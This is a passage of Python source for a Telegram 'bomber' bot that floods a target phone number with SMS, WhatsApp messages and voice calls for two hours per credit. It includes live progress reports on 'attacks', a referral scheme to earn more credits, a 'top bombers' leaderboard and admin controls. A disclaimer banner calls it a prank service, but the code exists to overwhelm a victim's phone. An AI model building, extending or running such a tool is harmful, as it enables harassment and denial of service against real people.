    max_duration = 2 * 3600
    update_interval = 5
    message_id = None

    for _ in range(max_duration // update_interval):
        if user_id not in active_sessions or not active_sessions[user_id]['is_active']:
            break
        elapsed = time.time() - start_time
        remaining = max_duration - elapsed
        if remaining <= 0:
            break
        percentage = (elapsed / max_duration) * 100
        progress_bar = create_progress_bar(percentage)

        with _connect() as conn:
            cur = conn.cursor()
            cur.execute('SELECT sms_sent, calls_made, whatsapp_sent FROM bombs WHERE bomb_id = ?', (bomb_id,))
            stats = cur.fetchone()

        if stats:
            sms, calls, whatsapp = stats
            sms_rate = int(sms / elapsed) if elapsed > 0 else 0
            call_rate = int(calls / elapsed) if elapsed > 0 else 0
            whatsapp_rate = int(whatsapp / elapsed) if elapsed > 0 else 0
            mode_label = {'all': 'SMS + WhatsApp + Voice', 'sms': 'SMS Only',
                          'whatsapp': 'WhatsApp Only', 'voice': 'Voice Only'}.get(mode, 'All')
            msg_text = (
                f"💥 *BOMBING IN PROGRESS*\n\n"
                f"🎯 Target: `{phone}`\n"
                f"⚙️ Mode: {mode_label}\n"
                f"⏰ Time left: {format_time(int(remaining))}\n"
                f"📊 Progress: {progress_bar} {percentage:.1f}%\n\n"
                f"📈 *Statistics:*\n"
                f"• 📱 SMS Sent: {sms:,}\n"
                f"• 📞 Calls Made: {calls:,}\n"
                f"• 💬 WhatsApp: {whatsapp:,}\n\n"
                f"⚡ *Current Rate:*\n"
                f"• {sms_rate} SMS/sec\n"
                f"• {whatsapp_rate} WhatsApp/sec\n"
                f"• {call_rate} Calls/sec\n\n"
                f"{BRAND_NAME} | {DEV_NAME}"
            )
            try:
                if message_id is None:
                    msg = bot.send_message(chat_id, msg_text, parse_mode='Markdown')
                    message_id = msg.message_id
                else:
                    bot.edit_message_text(msg_text, chat_id, message_id, parse_mode='Markdown')
            except Exception as e:
                if "message is not modified" not in str(e).lower():
                    print(f"progress update error: {e}")

        time.sleep(update_interval)

    if user_id in active_sessions and active_sessions[user_id]['is_active']:
        with _connect() as conn:
            cur = conn.cursor()
            cur.execute('SELECT sms_sent, calls_made, whatsapp_sent FROM bombs WHERE bomb_id = ?', (bomb_id,))
            final = cur.fetchone()
        if final:
            sms, calls, whatsapp = final
            total = sms + calls + whatsapp
            bot.send_message(
                chat_id,
                f"✅ *BOMBING COMPLETED*\n\n"
                f"🎯 Target: `{phone}`\n"
                f"⏰ Duration: 2 hours\n"
                f"📊 Total Attacks: *{total:,}*\n"
                f"• SMS: {sms:,}\n"
                f"• Calls: {calls:,}\n"
                f"• WhatsApp: {whatsapp:,}\n\n"
                f"💎 Credits used: 1\n"
                f"Check /profile for detailed stats.\n\n"
                f"{BRAND_NAME} | {DEV_NAME}",
                parse_mode='Markdown',
            )
        if user_id in bomber.stop_events:
            bomber.stop_events[user_id].set()
        active_sessions[user_id]['is_active'] = False


@bot.callback_query_handler(func=lambda call: call.data == "stop_bombing")
def handle_stop_menu(call):
    user_id = call.from_user.id
    if user_id in bomber.stop_events:
        bomber.stop_events[user_id].set()
        bot.answer_callback_query(call.id, "✅ Bombing stopped!")
        bot.send_message(call.message.chat.id, f"🛑 Bombing session stopped. — {BRAND_NAME}")
    else:
        bot.answer_callback_query(call.id, "❌ No active bombing session!")


@bot.callback_query_handler(func=lambda call: call.data.startswith("stop_"))
def handle_stop_bombing(call):
    try:
        user_id = int(call.data.split("_")[1])
        if user_id in bomber.stop_events:
            bomber.stop_events[user_id].set()
            bot.answer_callback_query(call.id, "✅ Bombing stopped!")
            bot.send_message(call.message.chat.id, f"🛑 Bombing session stopped. — {BRAND_NAME}")
        else:
            bot.answer_callback_query(call.id, "❌ No active bombing session!")
    except Exception:
        bot.answer_callback_query(call.id, "❌ Error stopping bombing!")


@bot.callback_query_handler(func=lambda call: call.data == "profile")
def handle_profile(call):
    user_id = call.from_user.id
    stats = get_user_stats(user_id)
    if not stats:
        bot.answer_callback_query(call.id, "❌ User not found!")
        return
    total = stats['total_sms'] + stats['total_calls'] + stats['total_whatsapp']
    bot.send_message(
        call.message.chat.id,
        f"📊 *YOUR PROFILE*\n\n"
        f"👤 User ID: `{user_id}`\n"
        f"💎 Credits: *{stats['credits']}*\n"
        f"💣 Total Bombs: *{stats['total_bombs']}*\n"
        f"🎯 Total Attacks: *{total:,}*\n\n"
        f"📈 *Detailed Stats:*\n"
        f"• SMS Sent: {stats['total_sms']:,}\n"
        f"• Calls Made: {stats['total_calls']:,}\n"
        f"• WhatsApp: {stats['total_whatsapp']:,}\n\n"
        f"📥 *Referral System:*\n"
        f"• Successful: {stats['successful_refs']}\n"
        f"• Pending: {stats['pending_refs']}\n"
        f"📅 Joined: {stats['join_date'].split()[0]}\n\n"
        f"*Get More Credits:*\n"
        f"Use /refer to get your referral link\n\n"
        f"{BRAND_NAME} | {DEV_NAME}",
        parse_mode='Markdown',
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "referral")
def handle_referral(call):
    user_id = call.from_user.id
    ref_link = get_referral_link(user_id)
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link",
                                     url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20awesome%20bot!"))
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))
    bot.send_message(
        call.message.chat.id,
        f"📈 *REFERRAL SYSTEM*\n\n"
        f"🔗 Your referral link:\n`{ref_link}`\n\n"
        f"*How it works:*\n"
        f"1. Share your link with friends\n"
        f"2. When they join using your link\n"
        f"3. You get *1 credit* automatically\n"
        f"4. They get 2 starting credits\n\n"
        f"*Your Benefits:*\n"
        f"• Unlimited credits potential\n"
        f"• Track referrals in /profile\n"
        f"• Credits added instantly\n\n"
        f"*Note:* Credits are deducted when bombing starts, even if stopped early.\n\n"
        f"{BRAND_NAME} | {DEV_NAME}",
        parse_mode='Markdown', reply_markup=keyboard,
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "leaderboard")
def handle_leaderboard(call):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('''
            SELECT u.user_id, u.username, u.first_name,
                   (COALESCE(SUM(b.sms_sent),0)+COALESCE(SUM(b.calls_made),0)+COALESCE(SUM(b.whatsapp_sent),0)) as total
            FROM users u
            LEFT JOIN bombs b ON u.user_id = b.user_id
            GROUP BY u.user_id
            ORDER BY total DESC
            LIMIT 10
        ''')
        top = cur.fetchall()

    if not top:
        bot.send_message(call.message.chat.id, f"No data yet. — {BRAND_NAME}")
        bot.answer_callback_query(call.id)
        return
    medals = ["🥇", "🥈", "🥉"]
    msg = f"🏆 *LEADERBOARD — TOP BOMBERS* ({BRAND_NAME})\n\n"
    for idx, (uid, uname, fname, total) in enumerate(top, 1):
        medal = medals[idx-1] if idx <= 3 else f"{idx}."
        name = fname or f"User {uid}"
        ud = f"@{uname}" if uname else ""
        msg += f"{medal} {name} {ud}\n   Attacks: {total:,}\n\n"
    bot.send_message(call.message.chat.id, msg, parse_mode='Markdown')
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "help")
def handle_help(call):
    bot.send_message(
        call.message.chat.id,
        f"🆘 *HELP & GUIDE* — {BRAND_NAME}\n\n"
        f"*How to use:*\n"
        f"1. Join our channel (required)\n"
        f"2. Use /start to begin\n"
        f"3. Click 'Start Bombing'\n"
        f"4. Choose your bombing mode\n"
        f"5. Enter target number\n"
        f"6. Bombing starts automatically\n\n"
        f"*Bombing Modes:*\n"
        f"• All Out: Uses all APIs\n"
        f"• SMS Only: SMS APIs\n"
        f"• WhatsApp Only: WhatsApp APIs\n"
        f"• Voice Only: Voice call APIs\n\n"
        f"*Features:*\n"
        f"• Ultra-fast bombing\n"
        f"• {len(SMS_APIS)+len(WHATSAPP_APIS)+len(VOICE_APIS)}+ APIs\n"
        f"• 2 hour duration\n"
        f"• Real-time progress\n"
        f"• Stop anytime\n"
        f"• Leaderboard\n\n"
        f"*Credits System:*\n"
        f"• Start with 2 credits\n"
        f"• 1 credit = 2 hours bombing\n"
        f"• Credit deducted when bombing starts\n"
        f"• Get more via referrals (/refer)\n\n"
        f"*Commands:*\n"
        f"/start - Start bot\n"
        f"/profile - Your stats\n"
        f"/refer - Referral link\n"
        f"/credits - Check credits\n"
        f"/help - This message\n\n"
        f"👨‍💻 Developer: {DEV_NAME}",
        parse_mode='Markdown',
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "contact_admin")
def handle_contact_admin(call):
    bot.send_message(
        call.message.chat.id,
        f"📞 *CONTACT ADMIN*\n\n"
        f"*Admin:* {OWNER_USERNAME}\n\n"
        f"*Reasons to contact:*\n"
        f"• Report bugs/issues\n"
        f"• Request more credits\n"
        f"• Partnership inquiries\n"
        f"• General questions\n\n"
        f"*Response Time:*\n"
        f"• Usually within 24 hours\n"
        f"• Please be patient\n\n"
        f"*Note:* Don't spam the admin!\n\n"
        f"{BRAND_NAME} | {DEV_NAME}",
        parse_mode='Markdown',
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_panel")
def handle_admin_panel(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    keyboard = InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        InlineKeyboardButton("📊 Stats", callback_data="admin_stats"),
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
    )
    keyboard.add(
        InlineKeyboardButton("➕ Add Credits", callback_data="admin_add_credits"),
        InlineKeyboardButton("➖ Remove Credits", callback_data="admin_remove_credits"),
    )
    keyboard.add(
        InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        InlineKeyboardButton("📈 Referrals", callback_data="admin_referrals"),
    )
    keyboard.add(InlineKeyboardButton("◀️ Back", callback_data="back_to_menu"))
    bot.send_message(
        call.message.chat.id,
        f"👑 *ADMIN PANEL* — {BRAND_NAME}\n\nSelect an option below:",
        parse_mode='Markdown', reply_markup=keyboard,
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_stats")
def handle_admin_stats(call):
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT COUNT(*) FROM users'); total_users = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM users WHERE DATE(join_date) = DATE("now")'); new_today = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM bombs'); total_bombs = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM bombs WHERE is_active = 1'); active_bombs = cur.fetchone()[0]
        cur.execute('SELECT COALESCE(SUM(credits), 0) FROM users'); total_credits = cur.fetchone()[0]
        cur.execute('SELECT COALESCE(SUM(sms_sent+calls_made+whatsapp_sent), 0) FROM bombs'); total_attacks = cur.fetchone()[0]
    bot.send_message(
        call.message.chat.id,
        f"📊 *ADMIN STATISTICS* — {BRAND_NAME}\n\n"
        f"👥 Total Users: *{total_users}*\n"
        f"🆕 New Today: *{new_today}*\n"
        f"💣 Total Bombs: *{total_bombs}*\n"
        f"⚡ Active Bombs: *{active_bombs}*\n"
        f"🎯 Total Attacks: *{total_attacks:,}*\n"
        f"💎 Total Credits: *{total_credits}*\n"
        f"📱 SMS APIs: {len(SMS_APIS)}\n"
        f"💬 WhatsApp APIs: {len(WHATSAPP_APIS)}\n"
        f"📞 Voice APIs: {len(VOICE_APIS)}\n"
        f"🤖 Bot: @{bot.get_me().username}\n"
        f"📢 Channel: `{CHANNEL_ID}`\n"
        f"👨‍💻 Developer: {DEV_NAME}",
        parse_mode='Markdown',
    )
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_broadcast")
def handle_admin_broadcast(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    msg = bot.send_message(
        call.message.chat.id,
        f"📢 *SEND BROADCAST MESSAGE* — {BRAND_NAME}\n\n"
        "Send the message you want to broadcast to all users.\n"
        "Type /cancel to abort",
        parse_mode='Markdown',
    )
    bot.register_next_step_handler(msg, process_broadcast)


def process_broadcast(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Broadcast cancelled.")
        return
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT user_id FROM users')
        users = [r[0] for r in cur.fetchall()]
    total = len(users)
    ok = fail = 0
    bot.send_message(message.chat.id, f"📤 Broadcasting to {total} users...")
    for uid in users:
        try:
            bot.copy_message(uid, message.chat.id, message.message_id)
            ok += 1
        except Exception:
            fail += 1
        time.sleep(0.05)
    rate = (ok / total * 100) if total else 0
    bot.send_message(
        message.chat.id,
        f"✅ *BROADCAST COMPLETE*\n\n"
        f"📤 Sent: *{ok}*\n❌ Failed: *{fail}*\n"
        f"📊 Rate: *{rate:.1f}%*\n\n"
        f"{BRAND_NAME} | {DEV_NAME}",
        parse_mode='Markdown',
    )


@bot.callback_query_handler(func=lambda call: call.data == "admin_add_credits")
def handle_admin_add_credits(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    msg = bot.send_message(
        call.message.chat.id,
        f"➕ *ADD CREDITS* — {BRAND_NAME}\n\nSend `user_id amount`\nExample: `123456789 5`\nType /cancel to abort",
        parse_mode='Markdown',
    )
    bot.register_next_step_handler(msg, process_add_credits)


def process_add_credits(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Cancelled.")
        return
    try:
        parts = message.text.split()
        uid, amt = int(parts[0]), int(parts[1])
        update_user_credits(uid, amt)
        try:
            u = get_user(uid)
            bot.send_message(uid, f"🎉 Admin added *{amt} credits*! Total: *{u[4] if u else '?'}*", parse_mode='Markdown')
        except Exception:
            pass
        bot.send_message(message.chat.id, f"✅ Added *{amt}* credits to `{uid}` — {BRAND_NAME}", parse_mode='Markdown')
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ Error: {e}")


@bot.callback_query_handler(func=lambda call: call.data == "admin_remove_credits")
def handle_admin_remove_credits(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    msg = bot.send_message(
        call.message.chat.id,
        f"➖ *REMOVE CREDITS* — {BRAND_NAME}\n\nSend `user_id amount`\nExample: `123456789 2`\nType /cancel to abort",
        parse_mode='Markdown',
    )
    bot.register_next_step_handler(msg, process_remove_credits)


def process_remove_credits(message):
    if message.text == '/cancel':
        bot.send_message(message.chat.id, "❌ Cancelled.")
        return
    try:
        parts = message.text.split()
        uid, amt = int(parts[0]), int(parts[1])
        update_user_credits(uid, -amt)
        try:
            u = get_user(uid)
            bot.send_message(uid, f"⚠️ Admin removed *{amt} credits*. Total: *{u[4] if u else '?'}*", parse_mode='Markdown')
        except Exception:
            pass
        bot.send_message(message.chat.id, f"✅ Removed *{amt}* credits from `{uid}` — {BRAND_NAME}", parse_mode='Markdown')
    except Exception as e:
        bot.send_message(message.chat.id, f"❌ Error: {e}")


@bot.callback_query_handler(func=lambda call: call.data == "admin_users")
def handle_admin_users(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    users = get_all_users()
    if not users:
        bot.send_message(call.message.chat.id, "❌ No users found!")
        return
    msg = f"👥 *ALL USERS* — {BRAND_NAME}\n\n"
    for i, (uid, uname, fname, credits) in enumerate(users[:50], 1):
        ud = f"@{uname}" if uname else "No username"
        msg += f"{i}. {fname} ({ud})\n   ID: `{uid}` | Credits: {credits}\n\n"
    if len(users) > 50:
        msg += f"... and {len(users)-50} more users"
    bot.send_message(call.message.chat.id, msg, parse_mode='Markdown')
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "admin_referrals")
def handle_admin_referrals(call):
    if call.from_user.id not in ADMIN_IDS:
        bot.answer_callback_query(call.id, "❌ Access denied!")
        return
    with _connect() as conn:
        cur = conn.cursor()
        cur.execute('SELECT COUNT(*) FROM referrals'); total_refs = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM referrals WHERE credit_claimed = 1'); claimed = cur.fetchone()[0]
        cur.execute('SELECT COUNT(*) FROM referrals WHERE credit_claimed = 0'); pending = cur.fetchone()[0]
        cur.execute('SELECT referrer_id, COUNT(*) as c FROM referrals GROUP BY referrer_id ORDER BY c DESC LIMIT 10')
        top = cur.fetchall()
    msg = (f"📈 *REFERRAL STATISTICS* — {BRAND_NAME}\n\n"
           f"📊 Total: *{total_refs}*\n✅ Claimed: *{claimed}*\n⏳ Pending: *{pending}*\n\n"
           f"🏆 *TOP 10:*\n")
    for i, (rid, cnt) in enumerate(top, 1):
        info = get_user(rid)
        fn = info[2] if info else "Unknown"
        un = info[1] if info else ""
        msg += f"{i}. {fn} (@{un})\n   ID: `{rid}` | Referrals: {cnt}\n\n"
    bot.send_message(call.message.chat.id, msg, parse_mode='Markdown')
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data == "back_to_menu")
def handle_back_to_menu(call):
    show_main_menu(call.message)
    bot.answer_callback_query(call.id)


# ==================== COMMAND SHORTCUTS ====================
@bot.message_handler(commands=['profile'])
def command_profile(message):
    handle_profile(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="profile"))


@bot.message_handler(commands=['refer'])
def command_refer(message):
    user_id = message.from_user.id
    ref_link = get_referral_link(user_id)
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link",
                                     url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20awesome%20bot!"))
    bot.send_message(
        message.chat.id,
        f"📈 *YOUR REFERRAL LINK*\n\n🔗 `{ref_link}`\n\n"
        f"*How it works:*\n• Share link with friends\n• When they join → you get *1 credit*\n"
        f"• They get 2 starting credits\n\n"
        f"Check /profile for referral stats\n\n{BRAND_NAME} | {DEV_NAME}",
        parse_mode='Markdown', reply_markup=keyboard,
    )


@bot.message_handler(commands=['credits'])
def command_credits(message):
    user = get_user(message.from_user.id)
    if user:
        bot.send_message(
            message.chat.id,
            f"💎 *YOUR CREDITS*\n\nAvailable: *{user[4]}*\n"
            f"Each bomb (2 hours): *1 credit*\n\n"
            f"Credit deducted when bombing starts.\nGet more via /refer\n\n{BRAND_NAME} | {DEV_NAME}",
            parse_mode='Markdown',
        )
    else:
        bot.send_message(message.chat.id, "❌ Use /start first.")


@bot.message_handler(commands=['help'])
def command_help(message):
    handle_help(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="help"))


@bot.message_handler(commands=['admin'])
def command_admin(message):
    handle_admin_panel(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="admin_panel"))


# ==================== BACKGROUND THREADS ====================
def check_referral_credits():
    while True:
        try:
            with _connect() as conn:
                cur = conn.cursor()
                cur.execute('''
                    SELECT r.referrer_id, r.referred_id
                    FROM referrals r
                    JOIN users u ON r.referred_id = u.user_id
                    WHERE r.credit_claimed = 0 AND u.is_approved = 1
                    LIMIT 10
                ''')
                rows = cur.fetchall()
            for referrer_id, referred_id in rows:
                if not claim_referral_credit(referrer_id, referred_id):
                    continue
                try:
                    ref_user = get_user(referred_id)
                    ref_name = ref_user[2] if ref_user else "Unknown"
                    bot.send_message(
                        referrer_id,
                        f"🎉 *REFERRAL CREDIT EARNED!*\n\n"
                        f"User *{ref_name}* joined using your link!\n"
                        f"You received *1 credit*!\n\n{BRAND_NAME} | {DEV_NAME}",
                        parse_mode='Markdown',
                    )
                except Exception:
                    pass
        except Exception as e:
            print(f"referral thread error: {e}")
        time.sleep(30)


# ==================== BANNER ====================
def print_banner():
    total_apis = len(SMS_APIS) + len(WHATSAPP_APIS) + len(VOICE_APIS)
    banner = rf"""
╔══════════════════════════════════════════════════════════╗
║     {BRAND_NAME}
║     Developer: {DEV_NAME}
║
║     ⚠️  Prank Service — Use Responsibly  ⚠️
║         NOT for harassment or illegal activities
╚══════════════════════════════════════════════════════════╝
    """
    print(banner)
    print("⚡ Python Bomber Bot v2.1 (patched)")
    print(f"📊 Total APIs loaded: {total_apis}")
    print(f"📱 SMS APIs: {len(SMS_APIS)}")
    print(f"📞 Voice APIs: {len(VOICE_APIS)}")
    print(f"💬 WhatsApp APIs: {len(WHATSAPP_APIS)}")
    print("=" * 60)


# ==================== MAIN ====================
if __name__ == "__main__":
    print_banner()
    init_db()

    for admin_id in ADMIN_IDS:
        create_user(admin_id, "admin", "Admin")
        update_user_credits(admin_id, 9997)

    # Render free-tier fix: bind a port so the scanner is happy
    start_health_server()

    threading.Thread(target=check_referral_credits, daemon=True).start()

    try:
        me = bot.get_me()
        print(f"🤖 Bot starting: @{me.username}")
    except Exception as e:
        print(f"❌ get_me failed — check BOT_TOKEN: {e}")
        raise
    print(f"👑 Admin IDs: {ADMIN_IDS}")
    print(f"📢 Channel: {CHANNEL_ID}")
    print("=" * 60)

    while True:
        try:
            bot.infinity_polling(skip_pending=True, timeout=60, long_polling_timeout=50)
        except Exception as e:
            print(f"❌ polling crashed: {e} — restarting in 5s")
            time.sleep(5)
